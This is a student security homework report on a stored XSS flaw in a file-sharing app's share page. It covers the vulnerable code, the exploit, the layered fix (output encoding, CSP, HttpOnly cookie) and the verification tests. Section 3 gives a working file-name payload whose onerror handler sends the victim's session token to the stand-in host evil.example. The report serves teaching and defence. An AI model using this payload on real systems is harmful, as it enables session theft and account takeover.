# HW2 — Cross-Site Scripting (stored XSS) and output handling

## 1. Vulnerable feature

The public share landing page: `GET /s/<token>`. Every recipient of a share link opens this
page to see what was shared and to download it. At tag `hw2-vulnerable` this page is rendered on
the server and embeds the **file name** — which the uploader chooses — straight into the HTML.

At tag `hw2-vulnerable`:

- Entry point: `SharePageController.java:29-48` (`page`) serves `GET /s/{token}` as `text/html`.
- Vulnerable code: `SharePageController.java:50-78` (`filePage`). The file name is concatenated
  into the HTML with no encoding, in three places: the `<title>` (`:61`), the `og:title`
  attribute (`:62`), and the `<h1>` heading (`:71`).

The file name is attacker-controlled: upload only validates the **extension**
(`FileService.java:81-83`); the rest of the name is stored verbatim as `original_filename`. So a
name such as `"<img src=x onerror=...>.txt"` passes upload (extension `txt` is allowed) and is
stored with the payload intact.

## 2. Attacker

Any registered SecShare user. They can upload files and create share links, but they are not
allowed to run code in another user's browser or take over another account. The attacker uploads
a file whose **name** is an HTML/JS payload, creates a public link, and sends it to a victim
(a colleague who also uses SecShare).

This is the same "malicious insider" from our threat model as HW1 — a normal logged-in user who
turns a feature meant for other users against them. In HW1 they read other users' data; here they
run script in another user's session.

## 3. Exploit

The file name is reflected into the share page unescaped, so an `<img>` whose `onerror` fires
executes attacker JavaScript on the SecShare origin.

Payload (the uploaded file's name):

```
<img src=x onerror="fetch('https://evil.example/c?t='+localStorage.getItem('secshare_token'))">.txt
```

Steps:

1. Attacker logs in, uploads a file with the name above (`POST /api/files/upload`).
2. Attacker creates a public link on it (`POST /api/files/{id}/shares` with `{"type":"LINK"}`) and
   gets a `/s/<token>` URL.
3. Attacker sends the link to the victim. The victim opens `GET /s/<token>`.
4. The server returns the name inside `<h1>…</h1>`; the browser parses the `<img>`, the broken
   `src` triggers `onerror`, and the attacker's script runs on the SecShare origin.

Run the test:

```bash
./mvnw test -Dtest=Hw2StoredXssE2ETest
```

Expected vs actual at `hw2-vulnerable`:

- Expected (safe): the share page shows the name as text, never as live markup.
- Actual: the response body contains the raw `<img src=x onerror=...>` tag, there is no CSP header,
  and the SPA keeps the JWT in `localStorage` where the injected script reads it. The test's
  safe-behaviour assertions fail, which shows the stored XSS.

## 4. Impact

At `hw2-vulnerable` the SPA stores the JWT in `localStorage.secshare_token`, so the payload
exfiltrates the victim's session token to an attacker-controlled host. With that token the attacker
calls the API as the victim — list, download and delete the victim's files, create and revoke
shares — i.e. **full account takeover**. Because the payload is stored in the file name, it fires
for every victim who opens the link, with no further action from the attacker.

Rating: **High**. Cross-user code execution leading to session theft and account takeover, from an
ordinary user account, triggered by simply viewing a shared link. (CWE-79: Improper Neutralization
of Input During Web Page Generation — Cross-site Scripting.)

## 5. Fix

See the diff between `hw2-vulnerable` and `hw2-fixed`. The page and its behaviour stay the same; the
file name is now shown as inert text. The root cause was that the name was treated as HTML markup
instead of data. We fixed that and added the two required defense layers on top.

Defense layers:

1. **Context-aware output encoding (the root-cause fix).** `SharePageController.filePage`
   (`SharePageController.java:65-80`) now encodes every attacker-controlled value with
   `HtmlUtils.htmlEscape` for the exact context it lands in: HTML text (`<title>`, `<h1>`, the meta
   line) and HTML attribute (`og:title`, `data-token`). `htmlEscape` neutralises `& < > " '`, which
   is correct for both an element body and a double-quoted attribute, so the payload renders as the
   literal text `&lt;img …&gt;`. The content type (also attacker-set at upload) is encoded the same
   way. The file name is never placed in a JavaScript or URL context.
2. **Content-Security-Policy header (defense in depth).** Every response from the share page carries
   `Content-Security-Policy: default-src 'self'; script-src 'self'; style-src 'self' 'unsafe-inline';
   img-src 'self' data:; object-src 'none'; base-uri 'none'; frame-ancestors 'none'`
   plus `X-Content-Type-Options: nosniff` (`SharePageController.java:37-39, 57-62`). Because
   `script-src` is `'self'` with no `'unsafe-inline'`, an injected inline handler like
   `onerror=` cannot execute even if an encoding gap were reintroduced. The page was rewritten to
   use an external script (`/share-link.js`) with no inline handlers, so it works under this strict
   policy.
3. **HttpOnly / SameSite session cookie (defense in depth).** Login now issues the JWT in an
   `HttpOnly`, `SameSite=Strict` cookie (`AuthController.java:51-56, 67-76`); the JWT filter reads
   it as a fallback to the `Authorization` header (`JwtAuthenticationFilter.java:37-48, 96-106`),
   and the SPA no longer keeps the token in `localStorage` (`index.html` — `authHeaders()` returns
   no header, auth rides the cookie). Because the cookie is `HttpOnly` it is unreadable from
   JavaScript, so even a successful XSS can no longer steal the session. `SameSite=Strict` also
   keeps the cookie off cross-site requests. A new `POST /api/auth/logout` expires the cookie.

## 6. Verification

Test: `tests/security/Hw2StoredXssE2ETest.java` (JUnit 5 with a Testcontainers Postgres, driving the
full HTTP stack). It is added to the Maven test phase via `build-helper-maven-plugin` (see `pom.xml`)
and runs in CI (`.github/workflows/security.yml`).

We used the recommended pattern (A6): the tests assert the **safe** behaviour, so they FAIL at
`hw2-vulnerable` and PASS at `hw2-fixed`:

- `stored_xss_in_filename_is_encoded_and_page_sends_csp` — uploads the payload file name, shares it,
  opens `/s/<token>` and asserts the raw `<img src=x onerror=` never appears in the HTML and that a
  `script-src 'self'` CSP header is present.
- `jwt_is_issued_in_an_httponly_samesite_cookie` — asserts login sets an `access_token` cookie with
  `HttpOnly` and `SameSite`, and that the cookie actually authenticates a request to
  `GET /api/auth/me` (so the defense is functional, not just a header).
- `benign_share_page_still_shows_the_real_filename` — a normal file name still renders, proving the
  real feature works.

CI is green for the fixed commit (the security workflow runs this test):
https://github.com/alperenmursalli/SecShare/actions/workflows/security.yml

## 7. Residual risk

- The strict CSP is scoped to the server-rendered share page, which is the surface that handled
  untrusted input. The legacy SPA dashboard (`index.html`) still relies on inline event handlers and
  cannot carry the same strict policy without a refactor; extending a nonce-based CSP to it is the
  next step. The dashboard already HTML-escapes every value it renders (`escapeHtml`), so it has no
  known injection today.
- Output encoding is applied by hand at each sink. A safer long-term move is a template engine that
  escapes by default, plus a CI check that flags string-built HTML, so nobody reintroduces a raw
  sink.
- The auth cookie is marked `Secure` only when `app.security.cookie-secure=true` (production). Over
  plain HTTP in local dev/tests it is sent without `Secure`; production must run behind TLS with the
  flag on.
- We reviewed the other output paths: the public meta API returns JSON (not HTML), and the dashboard
  escapes on render. This share page was the only place building HTML from user input.

## 8. Contribution

- Alperen Mursallı (05220000313): built the server-rendered share page and the exploit test, moved
  the session to the HttpOnly/SameSite cookie, wrote the report.
- Özgür Say (05220001004): implemented the context-aware output encoding and the Content-Security-
  Policy, migrated the SPA off `localStorage`, and updated the CI workflow.

Both of us can explain every line of the vulnerable and fixed code.
